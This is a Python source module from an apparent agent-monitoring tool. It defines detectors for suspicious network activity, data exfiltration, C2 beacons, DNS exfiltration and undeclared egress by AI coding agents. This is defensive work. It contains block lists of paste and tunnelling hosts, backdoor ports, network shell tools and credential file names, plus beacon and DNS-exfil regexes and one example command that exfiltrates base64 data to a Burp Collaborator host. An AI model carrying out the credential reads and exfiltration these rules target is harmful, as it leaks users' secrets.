"""Detectors for network anomalies and data exfiltration."""

from __future__ import annotations

import ipaddress
import re
import socket
import threading
import time
from collections import Counter

from agentwatch._regex import TINY_BOUND, compile_linear
from agentwatch.parser.models import Action, ActionBuffer
from agentwatch.parser.security_patterns import is_credential_like_path

from ..base import Category, SecurityDetector, Severity, Warning
from . import shell_words as _sw
from .secret_scanner import redact_truncate


class NetworkAnomalyDetector(SecurityDetector):
    """Detects unusual network activity patterns."""

    category = Category.NETWORK
    name = "network_anomaly"
    description = "Unusual network activity detected"

    # Known suspicious hosts/patterns
    SUSPICIOUS_HOSTS = [
        r"pastebin\.com",
        r"paste\.ee",
        r"hastebin\.com",
        r"ghostbin\.",
        r"transfer\.sh",
        r"file\.io",
        r"0x0\.st",
        r"ngrok\.io",
        r"localhost\.run",
        r"serveo\.net",
        r"webhook\.site",
        r"requestbin\.",
        r"pipedream\.net",
    ]

    # Suspicious ports
    SUSPICIOUS_PORTS = {
        4444,   # Metasploit default
        5555,   # Common backdoor
        6666,   # IRC/backdoor
        6667,   # IRC
        8080,   # Common proxy
        9001,   # Tor
        31337,  # Elite/backdoor
    }

    def __init__(self):
        self._host_pattern = compile_linear(
            "|".join(self.SUSPICIOUS_HOSTS),
            re.IGNORECASE
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        recent = buffer.last(20)

        for action in recent:
            # Check for suspicious hosts
            if action.network_host:
                if self._host_pattern.search(action.network_host):
                    return Warning(
                        category=self.category,
                        severity=Severity.HIGH,
                        signal="suspicious_host",
                        message=f"Connection to suspicious host: {action.network_host}",
                        details={
                            "host": action.network_host,
                            "port": action.network_port,
                        },
                    )

            # Check for suspicious ports
            if action.network_port and action.network_port in self.SUSPICIOUS_PORTS:
                return Warning(
                    category=self.category,
                    severity=Severity.HIGH,
                    signal="suspicious_port",
                    message=f"Connection to suspicious port: {action.network_port}",
                    details={
                        "host": action.network_host,
                        "port": action.network_port,
                    },
                )

            # Check commands for network activity
            if action.command:
                cmd = action.command.lower()
                if any(x in cmd for x in ["curl", "wget", "nc ", "ncat"]):
                    # Check if posting data somewhere
                    if any(x in cmd for x in ["-d ", "--data", "-X POST", "| curl"]):
                        return Warning(
                            category=self.category,
                            severity=Severity.MEDIUM,
                            signal="data_upload",
                            message="Data being uploaded via command line",
                            details={"command": redact_truncate(action.command, 80)},
                        )

        return None


# exfil_pattern is lowered to MEDIUM only for a plain docs lookup (Sprint 50).
# Exact, case-sensitive tool names: Claude Code's built-ins are spelled exactly
# so; any other spelling (an MCP or plugin tool) is unknown and stays HIGH.
# Each maps to the only input keys it may carry and the key that holds the
# text sent out (WebFetch's URL, WebSearch's query: a query reaches the search
# provider, so it can carry file contents and gets the same rules as a URL).
_DOCS_TOOLS = {
    "WebFetch": ("url", frozenset({"url", "prompt"})),
    "WebSearch": ("query", frozenset({"query", "allowed_domains", "blocked_domains"})),
}
_DOCS_TEXT_MAX = 200
_DOCS_PROMPT_MAX = 500  # WebFetch's prompt goes to a model with the page
# Query strings, fragments, userinfo, percent-encoding (non-ASCII is checked
# separately): each is a way to pack data into a URL or query.
_DOCS_FORBIDDEN = "?#@%"
# A volume cap, not a character cap: more than this many lookups in the
# window looks like a channel, not a docs lookup, and stays HIGH.
_DOCS_MAX_LOOKUPS = 2

# Credential files kept HIGH in a docs window on top of is_sensitive_path /
# is_credential_like_path. Exact strings only (lowercased, "/" separators):
# a file name, or a path suffix that must start at a directory boundary.
_DOCS_CREDENTIAL_NAMES = frozenset({
    ".env", ".pgpass", ".git-credentials", ".my.cnf", ".boto", ".s3cfg",
    "credentials.tfrc.json", ".terraformrc",
    # credential directories named on their own (a Grep/Glob path, `ls ~/.ssh`)
    ".ssh", ".gnupg", ".aws",
})
_DOCS_CREDENTIAL_SUFFIXES = (".docker/config.json", ".kube/config")
# .env.<anything> is a credential file, except these committed templates
# (exact suffixes). The benchmark docs session reads .env.example.
_DOCS_ENV_TEMPLATES = frozenset({".env.example", ".env.sample", ".env.template"})


def _norm_path(path: str) -> str:
    """"/" separators; the final component cut at its first ":" (an NTFS
    stream, `.env::$DATA`) and stripped of trailing spaces and dots, which
    Windows ignores (`.env ` opens .env). A drive letter (`C:/`) is the
    first component, so it is kept."""
    head, sep, last = path.replace("\\", "/").rpartition("/")
    return head + sep + last.split(":", 1)[0].rstrip(" .")


def _is_docs_credential_file(path: str) -> bool:
    """Exact names and suffixes. *path* must already be _norm_path'ed."""
    norm = path.lower()
    name = norm.rsplit("/", 1)[-1]
    if name in _DOCS_CREDENTIAL_NAMES:
        return True
    # .env, .env.local, a `.env*` glob: any name starting with .env except
    # the committed templates (exact names).
    bare = name.strip("*")
    if bare.startswith(".env") and bare not in _DOCS_ENV_TEMPLATES:
        return True
    return any(
        norm == suffix or norm.endswith("/" + suffix) for suffix in _DOCS_CREDENTIAL_SUFFIXES
    )


# Size caps, checked before any regex: the regex lists (auth.*\.json, ...)
# are superlinear on long text, so anything longer blocks the lowering
# without being matched.
_DOCS_TOKEN_MAX = 1024  # one path, token or Grep/Glob value (cost grows with its square)
_DOCS_COMMAND_MAX = 64 * 1024  # one command or Grep/Glob field, before splitting


def _is_credential_text(text: str) -> bool:
    """credential_access's patterns (is_credential_like_path, which also
    matches the Windows form of every part, #268; code_files: a word in a
    source file's name still counts here, so no lowering changes) on the raw text and on
    _norm_path's form (directory parts kept whole, so nothing matched before
    #268 is lost), and the exact names above on _norm_path's form. Text over
    _DOCS_TOKEN_MAX counts as a hit (no regex)."""
    if len(text) > _DOCS_TOKEN_MAX:
        return True
    norm = _norm_path(text)
    if _is_docs_credential_file(norm):
        return True
    forms = (text,) if norm == text else (text, norm)
    return any(is_credential_like_path(t, code_files=True) for t in forms)


# A shell command can reach the network without a network_host (the Claude
# Code parser sets one only from a tool's `url`), so a command in the window
# that names a URL or a network client keeps the finding HIGH. This only ever
# blocks the lowering; exact token matches (basename, ".exe" dropped), no regex.
_DOCS_NET_CLIENTS = frozenset({
    "curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp",
    "scp", "rsync", "ssh", "http", "https", "invoke-webrequest", "invoke-restmethod",
    "iwr", "irm",
})
_DOCS_TOKEN_STRIP = "\"'`$();|&<>{}"
# Every split character becomes a space, so glued punctuation separates
# words (`a|nc`, `make&&curl`, `x=$(curl`, `.pgpass>/tmp/x`, `--f=README`).
_DOCS_SPLIT = str.maketrans({c: " " for c in _DOCS_TOKEN_STRIP + "=,"})
# Environment dumps (exact basenames): printenv, /proc/<pid>/environ.
# `env` and `set` are deliberately not listed.
_DOCS_ENV_DUMPS = frozenset({"printenv", "environ"})


def _tokens(text: str) -> list[str]:
    """Words of *text* split on whitespace and on every _DOCS_SPLIT
    character. Not shell parsing: only used to block the lowering."""
    return text.translate(_DOCS_SPLIT).split()


def _basename(token: str) -> str:
    word = token.replace("\\", "/").rsplit("/", 1)[-1].lower()
    return word[:-4] if word.endswith(".exe") else word


def _command_may_reach_network(command: str) -> bool:
    if "://" in command or "/dev/tcp/" in command or "/dev/udp/" in command:
        return True  # a URL, or bash's network redirection
    return any(_basename(token) in _DOCS_NET_CLIENTS for token in _tokens(command))


def _plain_text(text: object) -> bool:
    return (
        isinstance(text, str)
        and 0 < len(text) <= _DOCS_TEXT_MAX
        and text.isascii()
        and not any(c in text for c in _DOCS_FORBIDDEN)
    )


def _is_docs_lookup(action: Action) -> bool:
    """A WebFetch/WebSearch whose outgoing text is short and plain."""
    spec = _DOCS_TOOLS.get(action.tool_name)
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input")
    if spec is None or not isinstance(tool_input, dict):
        return False
    key, allowed = spec
    if not set(tool_input) <= allowed:
        return False
    text = tool_input.get(key)
    if not _plain_text(text):
        return False
    if key == "url" and not text.lower().startswith(("https://", "http://")):
        return False
    prompt = tool_input.get("prompt")
    return prompt is None or (isinstance(prompt, str) and len(prompt) <= _DOCS_PROMPT_MAX)


_SEARCH_TOOLS = frozenset({"Grep", "Glob"})
_SEARCH_FIELDS = ("glob", "path", "pattern")


def _text_names_credentials(text: str) -> bool:
    """A command or Grep/Glob field: over _DOCS_COMMAND_MAX, or any word is a
    credential path or an environment dump."""
    if len(text) > _DOCS_COMMAND_MAX:
        return True
    return any(
        _basename(t) in _DOCS_ENV_DUMPS or _is_credential_text(t) for t in _tokens(text)
    )


def _search_targets_credentials(action: Action) -> bool:
    """A Grep/Glob whose glob, path or pattern names a credential file."""
    if action.tool_name not in _SEARCH_TOOLS:
        return False
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input")
    if not isinstance(tool_input, dict):
        return False
    return any(
        isinstance(value, str) and _text_names_credentials(value)
        for value in (tool_input.get(field) for field in _SEARCH_FIELDS)
    )


def _touches_credentials(action: Action) -> bool:
    """The action's file path, command words or Grep/Glob target name a
    credential (or dump the environment). Every input is size-capped first."""
    path = action.file_path
    if isinstance(path, str) and path and _is_credential_text(path):
        return True
    command = action.command
    if isinstance(command, str) and _text_names_credentials(command):
        return True  # `cat .env`, `base64 .env`, `printenv`
    return _search_targets_credentials(action)


def _examined_chars(action: Action) -> int:
    """Characters _touches_credentials would read for *action*."""
    raw = action.raw if isinstance(action.raw, dict) else {}
    tool_input = raw.get("input") if action.tool_name in _SEARCH_TOOLS else None
    fields = (
        [tool_input.get(f) for f in _SEARCH_FIELDS] if isinstance(tool_input, dict) else []
    )
    return sum(
        len(text) for text in (action.file_path, action.command, *fields)
        if isinstance(text, str)
    )


# Per check, the whole-buffer credential scan reads at most this many
# characters of actions it has not seen before; past it, the lowering is
# blocked (a buffer of crafted 64 KB commands would otherwise take minutes).
_DOCS_SCAN_BUDGET = 2 * 1024 * 1024


def _docs_lookup_window(recent: list[Action]) -> bool:
    """Every network action is a docs lookup, there are at most
    _DOCS_MAX_LOOKUPS of them, no MCP tool ran and no command may reach the
    network. Credential reads are checked over the whole session by
    DataExfiltrationDetector._session_touches_credentials.
    """
    lookups = 0
    for action in recent:
        if isinstance(action.tool_name, str) and action.tool_name.startswith("mcp__"):
            return False  # an MCP tool can read or send anything
        command = action.command
        if isinstance(command, str):
            if len(command) > _DOCS_COMMAND_MAX or _command_may_reach_network(command):
                return False
        if action.is_network:
            if not _is_docs_lookup(action):
                return False
            lookups += 1
    return lookups <= _DOCS_MAX_LOOKUPS


class DataExfiltrationDetector(SecurityDetector):
    """Detects patterns consistent with data exfiltration."""

    category = Category.EXFILTRATION
    name = "data_exfiltration"
    description = "Potential data exfiltration detected"

    def __init__(self, window: int = 30):
        self.window = window
        # id(action) -> (action, _touches_credentials verdict): each action is
        # checked once. The action is kept so a reused id never matches.
        self._seen: dict[int, tuple[Action, bool]] = {}

    def _session_touches_credentials(self, buffer: ActionBuffer) -> bool:
        """Any action still in the buffer (the window and before it) names a
        credential: file path, command words or Grep/Glob target. Also True
        when the actions not yet cached exceed _DOCS_SCAN_BUDGET characters
        (the verdicts computed so far are kept, so later checks progress)."""
        seen: dict[int, tuple[Action, bool]] = {}
        hit = False
        budget = _DOCS_SCAN_BUDGET
        for action in buffer.actions:
            kept = self._seen.get(id(action))
            if kept is not None and kept[0] is action:
                verdict = kept[1]
            else:
                budget -= _examined_chars(action)
                if budget < 0:
                    self._seen.update(seen)
                    return True
                verdict = _touches_credentials(action)
            seen[id(action)] = (action, verdict)
            hit = hit or verdict
        self._seen = seen
        return hit

    def check(self, buffer: ActionBuffer) -> Warning | None:
        # Any session length (no warm-up: short CI and `claude -p` runs are
        # checked too); the window is the same.
        recent = buffer.last(self.window)

        # Pattern: Multiple file reads followed by network activity
        file_reads = []
        network_after_reads = False

        for action in recent:
            if action.is_file_read and action.file_path:
                file_reads.append(action.file_path)

            if file_reads and action.is_network:
                network_after_reads = True
                break

        if network_after_reads and len(file_reads) >= 3:
            details = {"files_read": file_reads[:5], "file_count": len(file_reads)}
            severity = Severity.HIGH
            # A credential read anywhere earlier in the session (outside the
            # window too) keeps it HIGH.
            if (
                buffer.stats.credential_accesses == 0
                and _docs_lookup_window(recent)
                and not self._session_touches_credentials(buffer)
            ):
                severity = Severity.MEDIUM
                details["lowered"] = "docs_lookup"
            return Warning(
                category=self.category,
                severity=severity,
                signal="exfil_pattern",
                message=f"Network activity after reading {len(file_reads)} files",
                details=details,
            )

        # Pattern: Large data in outgoing messages
        for action in recent:
            if action.outgoing_data and len(action.outgoing_data) > 10000:
                return Warning(
                    category=self.category,
                    severity=Severity.MEDIUM,
                    signal="large_outgoing",
                    message=f"Large data payload ({len(action.outgoing_data)} bytes) in output",
                    details={"size_bytes": len(action.outgoing_data)},
                )

        return None


_OPTIONAL_GAP = r"(?:.*[^\w\n])?"


def beacon_split(patterns: list[str]) -> str:
    """C2CommunicationDetector's no-RE2 fallback form: `X(?:.*Y)?Z` as
    `X.*YZ|XZ`. The same matches and spans: `?` is greedy, so `re` tries the
    group first, then without it, at the same start; the split fallback
    breaks a tie at one start toward the earlier alternative."""
    out = []
    for p in patterns:
        if _OPTIONAL_GAP in p:
            out += [p.replace(_OPTIONAL_GAP, r".*[^\w\n]"), p.replace(_OPTIONAL_GAP, "")]
        else:
            out.append(p)
    return "|".join(out)


# curl / wget / nc options and words that can send a request somewhere other
# than the host it names (a proxy, --resolve, --connect-to, a config file, a
# wget -e command). A word holding "proxy" covers http_proxy=... and ALL_PROXY.
_REROUTE_OPTIONS = frozenset({
    "--proxy", "--preproxy", "--socks4", "--socks4a", "--socks5", "--socks5-hostname",
    "--connect-to", "--resolve", "--config", "--doh-url", "--execute", "--unix-socket",
    "--abstract-unix-socket",
})
_REROUTE_SHORT = frozenset("xKe")  # curl -x / -K, wget -e, nc -x (proxy)
_REROUTE_WORDS = ("proxy", "curl_home", "wgetrc", "curlrc")


def _reroutes(words) -> bool:
    for w in words:
        low = w.lower()
        if low in _REROUTE_OPTIONS or any(r in low for r in _REROUTE_WORDS):
            return True
        if len(w) > 1 and w[0] == "-" and w[1] != "-" and _REROUTE_SHORT & set(w[1:]):
            return True
    return False


def _clients_loopback(items: list, found: list[bool]) -> None:
    """Appends, for each network client (curl, wget, nc, ...) in *items* (a
    shell_words tree, substitutions included), whether every host it names
    is loopback and nothing reroutes it."""
    for statement in _sw._split(items, _sw._STATEMENT_ENDS):
        for element in _sw._split(statement, frozenset({"|"})):
            words = [w for w in element if isinstance(w, str)]
            client = _sw._client(words)
            if client is not None:
                args = words[client[1] + 1:]
                found.append(_sw._loopback_only(args) and not _reroutes(words))
            for child in element:
                if isinstance(child, list):
                    _clients_loopback(child, found)


def loopback_only_command(command: str) -> bool:
    """Every network client *command* runs (read as shell words: quoted
    prose and data heredocs left out) names only loopback hosts (localhost,
    127.0.0.0/8, ::1, 0.0.0.0), with no proxy or host override, and there is
    at least one. `sleep 2; curl -s localhost:3000/health` waits for a dev
    server; it reaches nothing outside this machine. False when no client is
    found (`curl $URL`, a client named only in text): the finding stays."""
    if not isinstance(command, str) or not command:
        return False
    found: list[bool] = []
    try:
        _clients_loopback(_sw._tree(_sw.command_words(command)), found)
    except Exception:  # shell_words changed or failed: keep the finding
        return False
    return bool(found) and all(found)


def _loopback_host(host: str) -> bool:
    from .local_defaults import loopback, split_port

    h = split_port(host.strip())
    return loopback(h) or h in ("0.0.0.0", "[::1]")


class C2CommunicationDetector(SecurityDetector):
    """Detects patterns consistent with command-and-control communication."""

    category = Category.NETWORK
    name = "c2_communication"
    description = "Potential C2 communication pattern detected"

    # C2 beacon patterns. Whole words only: "nc" inside "sync"/"function"
    # and "cron" inside "synchronous" flagged a KDE restart command (#41).
    # The word boundary before the program is spelled out as "a non-word
    # char before it" ([^\w\n] closing the .* gap), so RE2 can run it (no
    # \b mid-pattern); same lines match as with `.*\b`. Only whether a
    # command matches is used, never the span.
    BEACON_INDICATORS = [
        r"\bsleep\s+\d+\s*;(?:.*[^\w\n])?(?:curl|wget|nc)\b",  # Sleep + network
        r"\bwhile\s+true[^\w\n](?:.*[^\w\n])?(?:curl|wget)\b",  # Loop + network
        r"\bcron.*[^\w\n](?:curl|wget)\b",  # Scheduled network (cron, crontab)
    ]

    def __init__(self, window: int = 50):
        self.window = window
        # No RE2: split (agentwatch._regex), each optional `(?:.*[^\w\n])?`
        # written as two alternatives (beacon_split), so every alternative
        # runs exact at any length, one attempt per line the `.*` lands on.
        beacon = "|".join(self.BEACON_INDICATORS)
        self._pattern = compile_linear(
            beacon, re.IGNORECASE, bound=TINY_BOUND, split=True,
            fallback_form=beacon_split(self.BEACON_INDICATORS),
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        # Any session length (no warm-up: short CI and `claude -p` runs are
        # checked too); the window is the same.
        recent = buffer.last(self.window)

        # Check for beacon-like command patterns
        for action in recent:
            if (action.command and self._pattern.search(action.command)
                    and not loopback_only_command(action.command)):
                return Warning(
                    category=self.category,
                    severity=Severity.CRITICAL,
                    signal="c2_beacon",
                    message="Command pattern consistent with C2 beacon",
                    details={"command": redact_truncate(action.command, 80)},
                )

        # Check for regular network polling
        # Loopback (a local dev server, a debug port) is never a beacon.
        network_actions = [
            a for a in recent
            if a.is_network and not (a.network_host and _loopback_host(a.network_host))
        ]
        if len(network_actions) >= 5:
            # Check if hitting same host repeatedly
            hosts = [a.network_host for a in network_actions if a.network_host]
            host_counts = Counter(hosts)

            for host, count in host_counts.most_common(1):
                if count >= 4:
                    return Warning(
                        category=self.category,
                        severity=Severity.MEDIUM,
                        signal="repeated_beacon",
                        message=f"Repeated connections to {host} ({count}x)",
                        details={
                            "host": host,
                            "connection_count": count,
                        },
                    )

        return None


# Fallback window of the DNS exfiltration pattern (see its __init__).
DNS_BOUND = 256
# The dig alternative of DNS_EXFIL_PATTERNS and its no-RE2 fallback form.
DIG_ANY = r"dig\s+.*\."
DIG_ANY_SPLIT = r"dig[^\S\n].*\.|dig[^\S\n]*\n\s*(?=\S).*\."


class DNSExfiltrationDetector(SecurityDetector):
    """Detects potential DNS-based data exfiltration."""

    category = Category.EXFILTRATION
    name = "dns_exfiltration"
    description = "Potential DNS exfiltration detected"

    DNS_EXFIL_PATTERNS = [
        r"dig\s+.*\.",  # DNS queries
        r"nslookup\s+",
        r"host\s+\S+\.\S+\.",  # Subdomain queries
        r"curl.*\.burpcollaborator\.",
        r"curl.*\.oast\.",
        r"curl.*\.dnslog\.",
    ]

    def __init__(self):
        # `.*` between literals, quadratic per window on the `re` fallback (no
        # RE2): a 256-char window, about 3-5 s per MB of crafted input there.
        # 128 would meet 2 s/MB but miss realistic exfil commands
        # (curl https://$(... | base64).x.burpcollaborator.net).
        # split (no-RE2 fallback): `dig\s+.*\.` and the `curl.*` ones run as
        # one attempt per line; dig as two alternatives with the same matches
        # and spans (whitespace after dig on the line, or across a newline),
        # like takeover's socat (privilege.SOCAT_EXEC_SPLIT).
        dns = "|".join(self.DNS_EXFIL_PATTERNS)
        self._pattern = compile_linear(
            dns, re.IGNORECASE, bound=DNS_BOUND, split=True,
            fallback_form=dns.replace(DIG_ANY, DIG_ANY_SPLIT),
        )

    def check(self, buffer: ActionBuffer) -> Warning | None:
        recent = buffer.last(15)

        for action in recent:
            if action.command and self._pattern.search(action.command):
                return Warning(
                    category=self.category,
                    severity=Severity.HIGH,
                    signal="dns_exfil",
                    message="Potential DNS exfiltration pattern",
                    details={"command": redact_truncate(action.command, 80)},
                )

        return None


# Claude Code telemetry and auto-update, observed live from claude.exe 2026-10-15; add, don't guess
KNOWN_AGENT_HOSTS = ("http-intake.logs.us5.datadoghq.com", "downloads.claude.ai")

# Non-blocking DNS cache shared by all detector instances: host -> (resolved_at, ips).
# ponytail: IP-level matching, so a CDN IP shared with an allowed host masks an
# undeclared one, and DoH/VPN/proxy traffic isn't seen; refreshed sets are unioned
# (never shrink) so CDN rotation can't cause false positives.
_DNS: dict[str, tuple[float, frozenset[str]]] = {}
_INFLIGHT: set[str] = set()
_DNS_LOCK = threading.Lock()
_DNS_TTL = 300.0


def _daemon(fn) -> None:
    threading.Thread(target=fn, name="egress-dns", daemon=True).start()


def _refresh(host: str, resolve) -> None:
    try:
        ips = frozenset(info[4][0] for info in resolve(host, 443))
    except Exception:  # any failure: empty set, else the host stays pending forever
        ips = frozenset()
    with _DNS_LOCK:
        old = _DNS.get(host)
        _DNS[host] = (time.monotonic(), ips | old[1] if old else ips)
        _INFLIGHT.discard(host)


def _lookup(host: str, resolve, spawn) -> frozenset[str] | None:
    """Cached IPs of *host*; None while its first resolution is pending. A miss
    or a stale entry (re-resolved while the old set is still served) is looked
    up via *spawn*, a background thread by default."""
    with _DNS_LOCK:
        hit = _DNS.get(host)
        start = host not in _INFLIGHT and (hit is None or time.monotonic() - hit[0] > _DNS_TTL)
        if start:
            _INFLIGHT.add(host)
    if start:
        spawn(lambda: _refresh(host, resolve))
    hit = _DNS.get(host)
    return hit[1] if hit else None


def _ip(text: str):
    try:
        return ipaddress.ip_address(text)
    except ValueError:
        return None


def _flaggable(ip: str) -> bool:
    a = _ip(ip)
    return a is not None and not (
        a.is_loopback or a.is_link_local or a.is_multicast or a.is_unspecified
    )


class UndeclaredEgressDetector(SecurityDetector):
    """Flags endpoints seen on the wire that no declared host explains.

    Allowed: LLM provider hosts, KNOWN_AGENT_HOSTS and every network_host in
    the buffer, by resolved IP. Loopback/link-local/multicast/unspecified are
    never flagged; private (RFC 1918) addresses are.

    Limits: connections shorter than the sampler's poll interval are missed;
    matching is IP-level; editor-hosted sessions are never sampled, so they
    never carry observed endpoints.
    """

    category = Category.NETWORK
    name = "undeclared_egress"
    description = "Network connection no action declared"

    def __init__(self, resolve=socket.getaddrinfo, spawn=_daemon):
        self._resolve = resolve
        self._spawn = spawn
        self.pending = False  # last check waited on DNS: re-run it next refresh

    def check(self, buffer: ActionBuffer) -> Warning | None:
        self.pending = False
        seen = [
            (ip, port) for a in buffer.last(20) for ip, port in a.observed_endpoints or ()
            if _flaggable(ip)
        ]
        if not seen:
            return None  # one-shot scans never sample: no DNS
        # Here, not at module level: ai_detect pulls in psutil and every agent
        # adapter, and the health registry (the hook) imports this module.
        from agentwatch.ai_detect import AI_PROVIDERS

        hosts = {h for domains in AI_PROVIDERS.values() for h in domains}
        hosts.update(KNOWN_AGENT_HOSTS)
        # Whole buffer: a keep-alive socket from an early WebFetch can outlive 20 actions.
        hosts.update(a.network_host for a in buffer.actions if a.network_host)
        allowed: set[str] = set()
        pending = False
        for host in hosts:
            if _ip(host) is not None:
                allowed.add(host)
                continue
            ips = _lookup(host, self._resolve, self._spawn)
            pending |= ips is None
            allowed |= ips or set()
        if pending:
            self.pending = True
            return None  # warm-up: the next tick decides
        undeclared = list(dict.fromkeys(  # most recent first
            f"[{ip}]:{port}" if ":" in ip else f"{ip}:{port}"
            for ip, port in reversed(seen) if ip not in allowed
        ))
        if not undeclared:
            return None
        more = f" (+{len(undeclared) - 1} more)" if len(undeclared) > 1 else ""
        return Warning(
            category=self.category,
            severity=Severity.MEDIUM,
            signal="undeclared_egress",
            message=f"Undeclared egress to {undeclared[0]}{more}",
            details={
                "endpoint": undeclared[0],
                "undeclared": undeclared[:5],
                "count": len(undeclared),
            },
        )
